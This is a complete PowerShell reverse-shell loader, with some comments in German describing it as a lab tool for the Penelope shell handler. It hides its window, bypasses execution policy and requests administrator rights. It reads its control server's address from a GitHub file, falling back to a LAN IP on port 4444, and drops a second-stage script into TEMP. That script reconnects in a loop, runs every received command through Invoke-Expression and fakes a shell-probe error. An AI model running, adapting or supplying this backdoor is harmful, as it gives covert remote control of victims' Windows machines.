param([switch]$bg)
$E="SilentlyContinue";$ErrorActionPreference=$E;$ProgressPreference=$E
try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{}
$Port=4444
$IpUrl="https://raw.githubusercontent.com/theodiesch-debug/lab-ip/main/ip.txt?c=$([guid]::NewGuid().ToString('N'))"
$IpUrl2="https://github.com/theodiesch-debug/lab-ip/raw/main/ip.txt?c=$([guid]::NewGuid().ToString('N'))"
$IpApi="https://api.github.com/repos/theodiesch-debug/lab-ip/contents/ip.txt?ref=main" 
$isAdmin=([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if(-not $bg){$me=$PSCommandPath;if(-not $me){$me=$MyInvocation.MyCommand.Path};if($me){$a="-NoProfile -ExecutionPolicy Bypass -File `"$me`" -bg";$p=@{WindowStyle='Hidden';FilePath='powershell';ArgumentList=$a};if(-not $isAdmin){$p.Verb='RunAs'};Start-Process @p;exit}}
if(-not $isAdmin){exit 1}
# Alte Lab-Loader beenden, damit nicht mehrere Reconnect-Loops gleichzeitig laufen.
try{Get-CimInstance Win32_Process -Filter "Name='powershell.exe'"|Where-Object{$_.ProcessId -ne $PID -and $_.CommandLine -match 'k-[0-9a-f]{32}\\r\.ps1'}|ForEach-Object{Stop-Process -Id $_.ProcessId -Force -EA $E}}catch{}
# Single-Instance-Sperre: genau ein Loader pro Benutzer.
$mtx=$null
try{$mtx=[System.Threading.Mutex]::new($false,('Global\KiroLabPenelope_'+$env:USERNAME));if(-not $mtx.WaitOne(0,$false)){exit 0}}catch{}
function Cleanup{Remove-Item -LiteralPath $LabDir -Recurse -Force -EA $E}
$LabDir=Join-Path $env:TEMP ("k-"+[guid]::NewGuid().ToString("N"))
New-Item -ItemType Directory -Path $LabDir -Force|Out-Null
function Get-LabTargets($u,$u2,$a){
 # API zuerst (zuverlaessig), dann raw/github als Extra - alle kombinieren.
 $raws=@()
 try{$c=((Invoke-WebRequest -Uri ($a + "&c=$([guid]::NewGuid().ToString('N'))") -UseBasicParsing -TimeoutSec 8 -Headers @{ 'Accept'='application/vnd.github.v3.raw'; 'Cache-Control'='no-cache'; 'Pragma'='no-cache' }).Content); if($c -is [byte[]]){$c=[Text.Encoding]::UTF8.GetString($c)}; $raws+=[string]$c}catch{}
 try{$c=((Invoke-WebRequest -Uri $u -UseBasicParsing -TimeoutSec 8 -Headers @{ 'Cache-Control'='no-cache'; 'Pragma'='no-cache' }).Content); if($c -is [byte[]]){$c=[Text.Encoding]::UTF8.GetString($c)}; $raws+=[string]$c}catch{}
 try{$c=((Invoke-WebRequest -Uri $u2 -UseBasicParsing -TimeoutSec 8 -Headers @{ 'Cache-Control'='no-cache'; 'Pragma'='no-cache' }).Content); if($c -is [byte[]]){$c=[Text.Encoding]::UTF8.GetString($c)}; $raws+=[string]$c}catch{}
 $res=@()
 foreach($r in $raws){foreach($l in ([string]$r -split '\r?\n')){$t=$l.Trim();if($t){$res+=$t}}}
 @($res|ForEach-Object{$_.Trim()}|Where-Object{$_ -match '^([^:/\s]+):\d+$' -or $_ -match '^tcp://([^:/\s]+):\d+$'}|Select-Object -Unique)
}
$targets=@(Get-LabTargets $IpUrl $IpUrl2 $IpApi)
if(-not $targets){$targets=@("192.168.2.227:$Port")}
$tl=($targets|ForEach-Object{'"'+($_ -replace '"','')+'"'}) -join ','
$pl=@'
$ErrorActionPreference="SilentlyContinue"
try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{}
try{Add-Type -MemberDefinition '[DllImport("kernel32.dll")]public static extern uint SetThreadExecutionState(uint f);' -Name P -Namespace W -EA SilentlyContinue;[W.P]::SetThreadExecutionState(2147483651)|Out-Null}catch{}
function Get-LabTargets($u,$u2,$a){
 # API zuerst (zuverlaessig), dann raw/github als Extra - alle kombinieren.
 $raws=@()
 try{$c=((Invoke-WebRequest -Uri ($a + "&c=$([guid]::NewGuid().ToString('N'))") -UseBasicParsing -TimeoutSec 8 -Headers @{ 'Accept'='application/vnd.github.v3.raw'; 'Cache-Control'='no-cache'; 'Pragma'='no-cache' }).Content); if($c -is [byte[]]){$c=[Text.Encoding]::UTF8.GetString($c)}; $raws+=[string]$c}catch{}
 try{$c=((Invoke-WebRequest -Uri $u -UseBasicParsing -TimeoutSec 8 -Headers @{ 'Cache-Control'='no-cache'; 'Pragma'='no-cache' }).Content); if($c -is [byte[]]){$c=[Text.Encoding]::UTF8.GetString($c)}; $raws+=[string]$c}catch{}
 try{$c=((Invoke-WebRequest -Uri $u2 -UseBasicParsing -TimeoutSec 8 -Headers @{ 'Cache-Control'='no-cache'; 'Pragma'='no-cache' }).Content); if($c -is [byte[]]){$c=[Text.Encoding]::UTF8.GetString($c)}; $raws+=[string]$c}catch{}
 $res=@()
 foreach($r in $raws){foreach($l in ([string]$r -split '\r?\n')){$t=$l.Trim();if($t){$res+=$t}}}
 @($res|ForEach-Object{$_.Trim()}|Where-Object{$_ -match '^([^:/\s]+):\d+$' -or $_ -match '^tcp://([^:/\s]+):\d+$'}|Select-Object -Unique)
}
$targets=@(__T__)
$dp=__P__
while($true){
 # Ziel-Liste pro Runde frisch von GitHub holen (Endpoint wechselt bei Tunnel-Neustart).
 $cur=@(Get-LabTargets '__U__' '__U2__' '__A__')
 if(-not $cur){$cur=$targets}
 if($cur){$targets=$cur}

 $ok=$false;$stop=$false
 foreach($t in $targets){$h=$t;$p=$dp
  if($t -match '^tcp://(.+):([0-9]+)$'){$h=$Matches[1];$p=[int]$Matches[2]}
  elseif($t -match '^([^:]+):([0-9]+)$'){$h=$Matches[1];$p=[int]$Matches[2]}
  $c=[Net.Sockets.TcpClient]::new()
  try{$ar=$c.BeginConnect($h,$p,$null,$null);if(-not $ar.AsyncWaitHandle.WaitOne(3000,$false)){throw 1};$c.EndConnect($ar)}catch{$c.Dispose();continue}
  $s=$c.GetStream();$e=[Text.Encoding]::ASCII;$lf=[char]10;$cr=[char]13;$buf="";$alive=$true
  try{
   # Kein Read-Timeout: Penelope sendet erst etwas, wenn ein Befehl kommt.
   $s.ReadTimeout=[System.Threading.Timeout]::Infinite
   while($alive){[byte[]]$b=New-Object byte[] 65535;$n=0;try{$n=$s.Read($b,0,$b.Length)}catch{break};if($n -le 0){break};$buf+=$e.GetString($b,0,$n)
    while(($i=$buf.IndexOf($lf)) -ge 0){$line=$buf.Substring(0,$i+1);$buf=$buf.Substring($i+1);$cmd=$line.TrimEnd($cr,$lf);$out=""
     if($cmd -match '^__PENELOPE_STOP__'){$alive=$false;$stop=$true;break}
     elseif($cmd -match '^\s*([A-Za-z]{4})=([A-Za-z]{4})\s+[A-Za-z]{4}=[A-Za-z]{4};\s*echo'){$out="The term '$($Matches[1])=$($Matches[2])' is not recognized as the name of a cmdlet, function, script file, or operable program.`r`n"}
     elseif($cmd.Trim()){try{$out=(Invoke-Expression $cmd 2>&1|Out-String)}catch{$out=""}}
     try{$r=$e.GetBytes($out+"PS "+(Get-Location).Path+"> ");$s.Write($r,0,$r.Length);$s.Flush()}catch{$alive=$false;break}}
   }
  }finally{try{$c.Close()}catch{}};if($stop){exit 0};$ok=$true;break}
 if($ok){Start-Sleep -Seconds 2;continue}
 Start-Sleep -Seconds 5
}
try{[W.P]::SetThreadExecutionState(2147483648)|Out-Null}catch{}
'@
$pl=$pl.Replace('__T__',$tl).Replace('__P__',[string]$Port).Replace('__U__',$IpUrl).Replace('__U2__',$IpUrl2).Replace('__A__',$IpApi)
$sp=Join-Path $LabDir "r.ps1";Set-Content -Path $sp -Value $pl -Encoding ASCII
try{powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File $sp}finally{Cleanup}
